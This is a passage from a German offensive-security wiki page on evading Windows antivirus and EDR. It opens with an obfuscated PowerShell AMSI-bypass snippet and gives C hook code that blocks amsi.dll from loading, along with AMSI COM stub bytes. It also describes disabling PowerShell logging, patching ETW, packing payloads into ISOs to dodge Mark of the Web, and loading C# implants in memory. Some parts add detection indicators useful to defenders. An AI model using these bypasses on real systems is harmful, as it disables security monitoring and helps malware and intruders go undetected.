      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Beachten Sie, dass dies wahrscheinlich erkannt wird, sobald dieser Beitrag veröffentlicht ist. Sie sollten daher keinen Code veröffentlichen, wenn Sie unentdeckt bleiben möchten.

**Patchen des Speichers**

Diese Technik wurde ursprünglich von [@RastaMouse](https://twitter.com/_RastaMouse/) entdeckt. Dabei wird die Adresse der Funktion "AmsiScanBuffer" in amsi.dll gesucht, die für die Prüfung der vom Benutzer bereitgestellten Eingabe zuständig ist, und sie mit Anweisungen überschrieben, die den Code E_INVALIDARG zurückgeben. Dadurch liefert das Ergebnis der eigentlichen Prüfung den Wert 0, der als sauber interpretiert wird.

> [!TIP]
> Eine ausführlichere Erklärung finden Sie unter [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/).

Es gibt noch viele weitere Techniken, um AMSI mit PowerShell zu umgehen. Weitere Informationen dazu finden Sie auf [**dieser Seite**](basic-powershell-for-pentesters/index.html#amsi-bypass) und in [**diesem Repository**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>PowerShell-ScriptBlock-Schleusung über nicht übereinstimmende AST-Knoten

Ein PowerShell-`ScriptBlockAst` kann den **Quellbereich** eines geparsten Blocks mit dem **ausführbaren `EndBlock`** eines anderen kombinieren.<sup>[[58]](#references)[[59]](#references)</sup> AMSI und die Script-Block-Protokollierung können den harmlosen Quellbereich empfangen, während PowerShell die ersatzweise eingefügten Anweisungen kompiliert.<sup>[[58]](#references)</sup> Anders als die obigen `amsi.dll`-Patches verändert dies AMSI nicht.<sup>[[58]](#references)</sup> Die Abweichung betrifft den präparierten Skriptblock, nicht nachfolgende Skripte im Prozess.<sup>[[58]](#references)</sup>

Das folgende harmlose Beispiel erzeugt diese Abweichung und ruft das Ergebnis auf. Der Quellbereich lautet `Hello`; der kopierte Endblock führt stattdessen `World` aus.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Die veröffentlichten PowerShell-Snippets erstellen `$sb`, rufen es aber **nicht** auf; für dieses eigenständige Beispiel muss `& $sb` aufgerufen werden, damit die Abweichung sichtbar wird. Die ungenutzte Initialisierung von `System.Net.WebClient` ist nicht Teil des AST-Mechanismus.<sup>[[59]](#references)[[60]](#references)</sup> Die Script-Block-Protokollierung kann irreführenden Text aufzeichnen, doch die Modulprotokollierung kann weiterhin ausgeführte Befehle offenlegen.<sup>[[58]](#references)[[60]](#references)</sup> Dies ist keine vollständige Umgehung der Protokollierung. Das separate [Beispiel zur PowerShell-Modul- und Cmdlet-Auflösung](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) hat andere Voraussetzungen.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>AMSI-COM-Scanzeigerumleitung statt Patchen von `AmsiScanBuffer`

Bei einer weiteren prozesslokalen Umgehung bleibt der Einstiegspunkt `AmsiScanBuffer` unangetastet. Im beschriebenen 64-Bit-.NET-Loader wird ein AMSI-COM-Objekt mit der CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` erstellt; `Marshal.GetIUnknownForObject()` liefert den Schnittstellenzeiger, und sein VTable-Slot am Offset `0x18` dient als Ziel des Scan-Aufrufs. Der Loader patcht einen nativen Zeiger für `Console.Clear()` mit einem kleinen x64-Stub, ändert diesen VTable-Eintrag unter `VirtualProtect()` in den Stub und stellt anschließend den ursprünglichen Seitenschutz wieder her. Sowohl die 64-Bit-Zeigerbreite als auch das erwartete COM-Layout sind Voraussetzungen; dies ist kein allgemeiner Offset für beliebige AMSI-Schnittstellen oder Builds. Zu den zuvor beobachteten Phasen gehören das [Laden eines signierten AppDomainManager-Sidecars](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) und die [RESX-Deserialisierung](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Die beobachteten Stub-Bytes lauten `41 C7 00 01 00 00 00 33 C0 C3`: Sie schreiben **1** in den Ergebniszeiger `r8` und geben **0** in `eax` zurück. Die behauptete Meldung, das Scan-Ergebnis sei `AMSI_RESULT_CLEAN` (0), setzt also den Rückgabewert `S_OK` mit der Ausgabe-Enumeration gleich. In der dokumentierten Reihenfolge von `AMSI_RESULT` entspricht Ergebnis **1** dem Wert `AMSI_RESULT_NOT_DETECTED`; es liegt weiterhin unterhalb des Erkennungsschwellenwerts.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>AMSI blockieren, indem das Laden von amsi.dll verhindert wird (LdrLoadDll-Hook)

AMSI wird erst initialisiert, nachdem `amsi.dll` in den aktuellen Prozess geladen wurde. Eine robuste, sprachunabhängige Umgehung besteht darin, einen User-Mode-Hook auf `ntdll!LdrLoadDll` zu setzen, der einen Fehler zurückgibt, wenn das angeforderte Modul `amsi.dll` ist. Dadurch wird AMSI nie geladen und für diesen Prozess finden keine Scans statt.<sup>[[23]](#references)</sup>

Implementierungsübersicht (x64-C/C++-Pseudocode):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Hinweise
- Funktioniert gleichermaßen mit PowerShell, WScript/CScript und benutzerdefinierten Loadern (also allem, was andernfalls AMSI laden würde).
- Kombinieren Sie dies mit der Übergabe von Skripten über stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`), um lange Befehlszeilenartefakte zu vermeiden.
- Wurde bei Loadern beobachtet, die über LOLBins ausgeführt werden (z. B. `regsvr32`, das `DllRegisterServer` aufruft).

Das Tool **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** generiert ebenfalls Skripte zur Umgehung von AMSI.
Das Tool **[https://amsibypass.com/](https://amsibypass.com/)** generiert ebenfalls Skripte zum Umgehen von AMSI, die Signaturen vermeiden, indem benutzerdefinierte Funktionen, Variablen und Zeichenausdrücke zufällig generiert werden. Außerdem wird die Groß- und Kleinschreibung von PowerShell-Schlüsselwörtern zufällig variiert, um Signaturen zu vermeiden.

**Die erkannte Signatur entfernen**

Mit einem Tool wie **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** und **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** kannst du die erkannte AMSI-Signatur aus dem Speicher des aktuellen Prozesses entfernen. Dieses Tool durchsucht den Speicher des aktuellen Prozesses nach der AMSI-Signatur und überschreibt sie anschließend mit NOP-Anweisungen, wodurch sie effektiv aus dem Speicher entfernt wird.

**AV-/EDR-Produkte, die AMSI verwenden**

Eine Liste von AV-/EDR-Produkten, die AMSI verwenden, findest du unter **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**PowerShell-Version 2 verwenden**
Wenn du PowerShell-Version 2 verwendest, wird AMSI nicht geladen. Daher kannst du deine Skripte ausführen, ohne dass sie von AMSI überprüft werden. So geht's:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>PowerShell-Protokollierung

Die PowerShell-Protokollierung ist eine Funktion, mit der alle auf einem System ausgeführten PowerShell-Befehle protokolliert werden können. Das kann für Audits und die Fehlerbehebung nützlich sein, aber auch ein **Problem für Angreifer darstellen, die der Erkennung entgehen wollen**.

Um die PowerShell-Protokollierung zu umgehen, kannst du die folgenden Techniken verwenden:

- **PowerShell-Transkription und Modulprotokollierung deaktivieren**: Dazu kannst du ein Tool wie [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) verwenden.
- **PowerShell-Version 2 verwenden**: Wenn du PowerShell-Version 2 verwendest, wird AMSI nicht geladen. Daher kannst du deine Skripte ausführen, ohne dass sie von AMSI überprüft werden. So geht's: `powershell.exe -version 2`
- **Eine nicht verwaltete PowerShell-Sitzung verwenden**: Verwende [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell), um PowerShell zu hosten, ohne `powershell.exe` zu starten (wie bei Cobalt Strikes `powerpick`). Damit werden Schutzmaßnahmen umgangen, die speziell an den Prozess `powershell.exe` gebunden sind. AMSI, die Script-Block-Protokollierung oder andere PowerShell-Schutzmaßnahmen werden dadurch jedoch nicht automatisch deaktiviert. Welche Schutzmaßnahmen greifen, hängt von der Laufzeitumgebung und der Host-Implementierung ab.


## <span class="translation-source-anchor" id="obfuscation"></span>Verschleierung

> [!TIP]
> Bei mehreren Verschleierungstechniken werden Daten verschlüsselt. Dadurch erhöht sich die Entropie der Binärdatei, sodass AV- und EDR-Systeme sie leichter erkennen können. Sei dabei vorsichtig und wende die Verschlüsselung gegebenenfalls nur auf bestimmte Codeabschnitte an, die vertraulich sind oder verborgen werden müssen.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>ConfuserEx-geschützte .NET-Binärdateien entschleiern

Bei der Analyse von Malware, die ConfuserEx 2 (oder kommerzielle Forks davon) verwendet, stößt man häufig auf mehrere Schutzebenen, die Decompiler und Sandboxes blockieren.  Der folgende Arbeitsablauf **stellt einen nahezu originalgetreuen IL-Code wieder her** , der anschließend mit Tools wie dnSpy oder ILSpy zu C# dekompiliert werden kann.<sup>[[10]](#references)</sup>

1.  Entfernen des Manipulationsschutzes – ConfuserEx verschlüsselt jeden *Methodenkörper* und entschlüsselt ihn im statischen Konstruktor des *Moduls* (`<Module>.cctor`).  Außerdem wird die PE-Prüfsumme geändert, sodass jede Modifikation zum Absturz der Binärdatei führt.  Verwende **AntiTamperKiller** , um die verschlüsselten Metadatentabellen zu finden, die XOR-Schlüssel wiederherzustellen und eine bereinigte Assembly zu schreiben:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Die Ausgabe enthält die sechs Parameter des Manipulationsschutzes (`key0-key3`, `nameHash`, `internKey`), die beim Erstellen eines eigenen Entpackers nützlich sein können.

2.  Wiederherstellung von Symbolen und Kontrollfluss – Übergib die *bereinigte* Datei an **de4dot-cex** (einen ConfuserEx-kompatiblen Fork von de4dot).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Flags:
     • `-p crx` – wählt das Profil für ConfuserEx 2 aus
     • de4dot macht die Kontrollflussabflachung rückgängig, stellt ursprüngliche Namespaces, Klassen- und Variablennamen wieder her und entschlüsselt konstante Zeichenfolgen.

3.  Proxy-Aufrufe entfernen – ConfuserEx ersetzt direkte Methodenaufrufe durch einfache Wrapper (sogenannte *Proxy-Aufrufe*), um die Dekompilierung weiter zu erschweren. Entferne sie mit **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Nach diesem Schritt sollten Sie normale .NET-APIs wie `Convert.FromBase64String` oder `AES.Create()` statt undurchsichtiger Wrapper-Funktionen (`Class8.smethod_10`, …) sehen.

4.  Manuelle Bereinigung – führen Sie die resultierende Binärdatei unter dnSpy aus und suchen Sie nach großen Base64-Blobs oder der Verwendung von `RijndaelManaged`/`TripleDESCryptoServiceProvider`, um die *tatsächliche* Payload zu finden. Oft speichert die Malware sie als TLV-kodiertes Byte-Array, das innerhalb von `<Module>.byte_0` initialisiert wird.

Die obige Kette stellt den Ausführungsfluss wieder her, **ohne** dass das bösartige Sample ausgeführt werden muss – nützlich bei der Arbeit auf einer Offline-Workstation.

> 🛈  ConfuserEx erzeugt ein benutzerdefiniertes Attribut namens `ConfusedByAttribute`, das als IOC zur automatischen Triage von Samples verwendet werden kann.

#### <span class="translation-source-anchor" id="one-liner"></span>Einzeiler
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C#-Obfuscator**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Ziel dieses Projekts ist es, einen Open-Source-Fork der Compiler-Suite [LLVM](http://www.llvm.org/) bereitzustellen, der die Softwaresicherheit durch [Code-Obfuskation](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) und Manipulationsschutz verbessern kann.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator zeigt, wie sich mit der Sprache `C++11/14` zur Kompilierzeit obfuskierter Code erzeugen lässt, ohne externe Tools zu verwenden oder den Compiler zu verändern.
- [**obfy**](https://github.com/fritzone/obfy): Fügt eine Ebene obfuskierter Operationen hinzu, die vom C++-Template-Metaprogrammierungs-Framework erzeugt werden und es der Person, die die Anwendung knacken möchte, etwas schwerer machen.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz ist ein x64-Binärdatei-Verschleierer, der verschiedene PE-Dateien verschleiern kann, darunter: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame ist eine einfache Engine für metamorphe Codes in beliebigen ausführbaren Dateien.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator ist ein feingranulares Code-Obfuskations-Framework für von LLVM unterstützte Sprachen, das ROP (Return-Oriented Programming) verwendet. ROPfuscator obfuskiert ein Programm auf Assembly-Code-Ebene, indem es reguläre Anweisungen in ROP-Ketten umwandelt und so unser gewohntes Verständnis eines normalen Kontrollflusses untergräbt.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt ist ein in Nim geschriebener .NET-PE-Crypter.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor kann vorhandene EXE-/DLL-Dateien in Shellcode umwandeln und anschließend laden

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM-Compiler-gestütztes Self-Masking pro Funktion

Anstatt ein gesamtes Implantat nur während seiner Ruhephase zu maskieren, kann ein modifiziertes LLVM-X86-Backend ausgewählte Funktionen XOR-maskiert halten, solange sie inaktiv sind. Der Function-Peekaboo-PoC wählt entmangelte Namen aus, die `REG_` enthalten, fügt positionsunabhängige Prolog- und Epilog-Stubs um den endgültigen Maschinencode ein und gibt einen gemeinsamen Maskierungs-Handler in `.text` aus; Die Signaturen auf Quelltextebene und die Windows-x64-Aufrufkonvention bleiben unverändert.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Kontrollflussumwandlung im Backend

Dies gehört hinter die Instruktionsauswahl und Optimierung, da die Umwandlung **jeden ausgegebenen Rücksprung** erfassen und das genaue x86-Layout kennen muss. Ein `MachineFunctionPass` vor der Ausgabe findet das letzte `MachineInstr::isReturn()`, löscht es, sodass der letzte Pfad in den angefügten Epilog übergeht, und ersetzt frühere Rücksprünge durch `JMP_1 handler`. Behalten Sie jeglichen vom Compiler generierten Stack-/Frame-Abbau vor jedem Rücksprung bei; leiten Sie nur die Rücksprunginstruktion um.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` und `emitFunctionBodyEnd()` geben die funktionsspezifischen Stubs aus, während `emitEndOfAsmFile()` den Handler ausgibt. Zwischen den Emissionsphasen geteilte Symbole ermöglichen es einem Prolog-Branch, sein späteres Epilog-Ziel anzusteuern; für ein manuell ausgegebenes nahes `je` schreiben Sie `0F 84`, gefolgt vom vier Byte großen MC-Ausdruck `target - address_after_je`. Aufrufe und Sprünge zum Handler können stattdessen als `MCInst`-Objekte ausgegeben werden (`CALL64pcrel32` und `JMP_1`). Eine Pass-Implementierung muss für eine nicht ausgewählte Funktion `false` zurückgeben, wenn sie nichts geändert hat; der PoC gibt auf diesem Pfad fälschlicherweise `true` zurück.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadaten und Initialisierung vor dem CRT

Der PoC legt einen XOR-Schlüssel und 16 Byte große Datensätze mit einem vom Loader relocierten Funktionszeiger sowie einer Laufzeitlänge in `.funcmeta` ab. Obwohl das C-Feld ein `uint32_t` ist, greift der Handler an Datensatz-Offset `+8` auf ein QWORD zu, wodurch die Länge und ihr Padding gelesen werden; anschließend rückt er um `0x10` weiter. PE-Abschnittsnamen sind nur acht Byte lang, daher sieht die Laufzeitabfrage `.funcmet`. Ein externer Patcher fügt einen ausführbaren `.stub` hinzu, speichert die ursprüngliche Entry-Point-RVA im Stub und leitet `AddressOfEntryPoint` um; der PIC-Stub ermittelt die Image-Basis über `gs:[0x60]` → `[PEB+0x10]`, durchläuft PE32+-Imports, um ein bereits importiertes `VirtualProtect` aufzulösen, und wird vor dem CRT ausgeführt.<sup>[[38]](#references)[[39]](#references)</sup>

Bei der Initialisierung wird ein Sentinel in `gs:[0xE8]` gesetzt und jede Metadatenfunktion aufgerufen. Der dauerhaft lesbare Prolog speichert den Funktionsanfang in `gs:[0xF0]`, erkennt den Sentinel und überspringt den noch unverschlüsselten Funktionsrumpf. Das Epilog verwendet anschließend `call handler`; nachdem der Handler 13 Register (`0x68` Byte) gesichert hat, ist die Rücksprungadresse bei `[rsp+0x68]` das Ende der transformierten Funktion, sodass `end - start` in ihren Metadatensatz geschrieben werden kann. Der Stub löscht den Sentinel und springt zu `ImageBase + original_entry_point_RVA`, nachdem alle Funktionsrümpfe maskiert wurden.<sup>[[38]](#references)[[39]](#references)</sup>

Bei einem normalen Aufruf ruft der Prolog denselben symmetrischen Handler auf, um den Funktionsrumpf zu entschlüsseln. Der letzte Pfad fällt in das angehängte Epilog, während jeder frühere Rücksprung direkt zum gemeinsamen Handler springt. Auch das normale Epilog verwendet `jmp handler` statt `call`; nach dem erneuten Maskieren verbraucht das `ret` des Handlers somit die Rücksprungadresse des ursprünglichen Aufrufers und erhält das Funktionsergebnis in `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Maskierungsprimitive und Analyseindikatoren

Der Handler findet den aktuellen Datensatz, überspringt den festen sichtbaren Prolog (in diesem Build `0x46` Byte), setzt den restlichen Bereich auf `PAGE_EXECUTE_READWRITE`, führt byteweise ein XOR mit dem niederwertigen Schlüsselbyte aus und setzt den Bereich anschließend auf `PAGE_EXECUTE_READ`. Dieselbe Schleife entschlüsselt daher beim Eintritt und verschlüsselt bei jedem normalen Beenden erneut.<sup>[[38]](#references)[[39]](#references)</sup>

Zu den aussagekräftigen Indikatoren für dieses Design gehören:<sup>[[38]](#references)[[39]](#references)</sup>

- ein Einstiegspunkt innerhalb eines ausführbaren `.stub` und ein Abschnitt `.funcmet`, der einen Schlüssel sowie relocierte Zeiger in `.text` enthält;
- PEB-, Importtabellen- und Abschnittstabellen-Parsing vor dem CRT, gefolgt von Aufrufen über jeden Metadatenzeiger;
- identische PIC-Prologe mit `call`/`pop` und zahlreiche Rücksprungstellen, die zu einem einzelnen Handler umgeleitet werden;
- schreibt in `gs:[0xE8]`, `gs:[0xF0]` und `gs:[0xF8]`, gefolgt von wiederholten `VirtualProtect`-Übergängen und byteweisen XOR-Schreibvorgängen in ausführbare, dateigestützte Speicherseiten.

Dabei handelt es sich um eine Umgehung von Speicherscannern, nicht um kryptografischen Schutz: Die gepatchte Datei enthält weiterhin den ursprünglichen Klartextcode, und ein Debugger kann bei `VirtualProtect` oder der XOR-Schleife anhalten und die aktive Funktion auslesen. Das Ein-Byte-XOR, die lesbaren Metadaten und die feste Grenze bei `0x46` machen auch die Offline-Wiederherstellung einfach.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Die TEB-Slots des PoC sind threadlokal, aber die geänderten Codeseiten gelten prozessweit. Bei gleichzeitigem oder rekursivem Aufruf können daher Anweisungen erneut umgeschaltet werden, während ein anderer Aufruf gerade ausgeführt wird; auch Ausnahmen und nichtlokale Sprünge können dazu führen, dass die erneute Verschleierung umgangen wird. Eine robuste Implementierung muss die Umschaltungen synchronisieren, den über `lpflOldProtect` tatsächlich zurückgegebenen Schutz wiederherstellen, fest codierte Stub-Längen vermeiden, sowohl `call`- als auch `jmp`-Pfade auf die Stack-Ausrichtung unter x64 prüfen und nach dem Überschreiben ausführbarer Bytes `FlushInstructionCache` aufrufen. Microsoft überträgt die Verantwortung für die Kohärenz des Instruktionscaches bei Änderungen an ausführbarem Code ausdrücklich dem Aufrufer.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen und MoTW

Möglicherweise ist Ihnen dieser Bildschirm schon einmal begegnet, als Sie bestimmte ausführbare Dateien aus dem Internet heruntergeladen und ausgeführt haben.

Microsoft Defender SmartScreen ist ein Sicherheitsmechanismus, der Endbenutzer davor schützen soll, potenziell schädliche Anwendungen auszuführen.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen arbeitet hauptsächlich reputationsbasiert. Das bedeutet, dass bei selten heruntergeladenen Anwendungen SmartScreen ausgelöst wird, wodurch der Endbenutzer gewarnt und daran gehindert wird, die Datei auszuführen (sie lässt sich jedoch weiterhin über „Weitere Informationen“ -> „Trotzdem ausführen“ starten).

**MoTW** (Mark of the Web) ist ein [alternativer NTFS-Datenstrom](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) mit dem Namen Zone.Identifier, der beim Herunterladen von Dateien aus dem Internet automatisch zusammen mit der URL erstellt wird, von der die Datei heruntergeladen wurde.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Überprüfen des Zone.Identifier-ADS einer aus dem Internet heruntergeladenen Datei.</p></figcaption></figure>

> [!TIP]
> Wichtig ist, dass ausführbare Dateien, die mit einem **vertrauenswürdigen** Signaturzertifikat signiert sind, **SmartScreen nicht auslösen**.

Eine sehr wirksame Möglichkeit, zu verhindern, dass Ihre Payloads den Mark of the Web erhalten, besteht darin, sie in einen Container wie eine ISO-Datei zu verpacken. Das liegt daran, dass Mark of the Web (MoTW) **nicht** auf **Volumes ohne NTFS** angewendet werden kann.

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) ist ein Tool, das Payloads in Ausgabecontainern verpackt, um den Mark of the Web zu umgehen.

Beispiel für die Verwendung:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Hier sehen Sie eine Demo, in der SmartScreen umgangen wird, indem Payloads mithilfe von [PackMyPayload](https://github.com/mgeeky/PackMyPayload/) in ISO-Dateien verpackt werden.

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) ist ein leistungsfähiger Protokollierungsmechanismus in Windows, mit dem Anwendungen und Systemkomponenten **Ereignisse protokollieren** können. Sicherheitsprodukte können ihn jedoch auch zur Überwachung und Erkennung schädlicher Aktivitäten verwenden.

Ähnlich wie sich AMSI deaktivieren (umgehen) lässt, kann auch die Funktion **`EtwEventWrite`** eines Benutzerprozesses so geändert werden, dass sie sofort zurückkehrt, ohne Ereignisse zu protokollieren. Dazu wird die Funktion im Speicher so gepatcht, dass sie sofort zurückkehrt und die ETW-Protokollierung für diesen Prozess effektiv deaktiviert.

Weitere Informationen finden Sie unter **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) und [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## C#-Assembly-Reflection

Das Laden von C#-Binärdateien in den Speicher ist schon seit geraumer Zeit bekannt und nach wie vor eine sehr gute Möglichkeit, Post-Exploitation-Tools auszuführen, ohne von Antivirenprogrammen entdeckt zu werden.

Da die Payload direkt in den Arbeitsspeicher geladen wird, ohne die Festplatte zu berühren, müssen wir uns nur darum kümmern, AMSI für den gesamten Prozess zu patchen.

Die meisten C2-Frameworks (Sliver, Covenant, Metasploit, Cobalt Strike, Havoc usw.) bieten bereits die Möglichkeit, C#-Assemblies direkt im Arbeitsspeicher auszuführen. Dafür gibt es jedoch verschiedene Methoden:

- **Abzweigen\&Ausführen**

Dabei wird **ein neuer Opferprozess gestartet**, der Post-Exploitation-Schadcode in diesen neuen Prozess injiziert, der Schadcode ausgeführt und anschließend der neue Prozess beendet. Diese Methode hat sowohl Vor- als auch Nachteile. Der Vorteil von Fork and Run besteht darin, dass die Ausführung **außerhalb** unseres Beacon-Implantatprozesses stattfindet. Das bedeutet: Wenn bei unserer Post-Exploitation-Aktion etwas schiefgeht oder entdeckt wird, ist die **Wahrscheinlichkeit deutlich höher** , dass unser **Implantat überlebt.** Der Nachteil besteht darin, dass die **Wahrscheinlichkeit höher** ist, von **verhaltensbasierten Erkennungen** entdeckt zu werden.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Inline**

Dabei wird der Post-Exploitation-Schadcode **in den eigenen Prozess** injiziert. So muss kein neuer Prozess erstellt und von einer AV-Lösung gescannt werden. Der Nachteil besteht jedoch darin, dass bei Problemen während der Ausführung der Payload die **Wahrscheinlichkeit deutlich höher** ist, dass wir unseren **Beacon verlieren** , da der Prozess abstürzen könnte.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Wenn du mehr über das Laden von C#-Assemblies erfahren möchtest, lies bitte diesen Artikel [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) und den dazugehörigen InlineExecute-Assembly-BOF ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Du kannst C#-Assemblies auch **aus PowerShell** laden. Sieh dir dazu [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) und [das Video von S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk) an.

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>NativeAOT-WebAssembly-Neupaketierung von .NET-Tools (WasmForge)

Normale `execute-assembly`-Techniken hinterlassen erkennbare MSIL und initialisieren schließlich eine CLR. **WasmForge** ändert stattdessen die Ausführungsumgebung: Es migriert ein C#-Projekt auf das experimentelle NativeAOT-LLVM-WASI-Ziel, kompiliert es vorab zu WebAssembly und bettet das Modul in einen Windows-PE-Host auf Basis von Wazero ein. Der resultierende Prozess benötigt weder die CLR des Ziels noch JIT oder den `dotnet`-Host. Regeln, die ausschließlich auf verwalteten Assembly-Namen, dem Laden der CLR, AMSI oder .NET-ETW basieren, erhalten daher keinen direkten Einblick. Dies ist eine Umgehungs- und Paketierungstechnik, kein Umgehen einer Berechtigungsgrenze – der Gastprozess behält die Berechtigungen und das beobachtbare Betriebssystemverhalten des ursprünglichen Tools bei.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Ein C#-Projekt erstellen

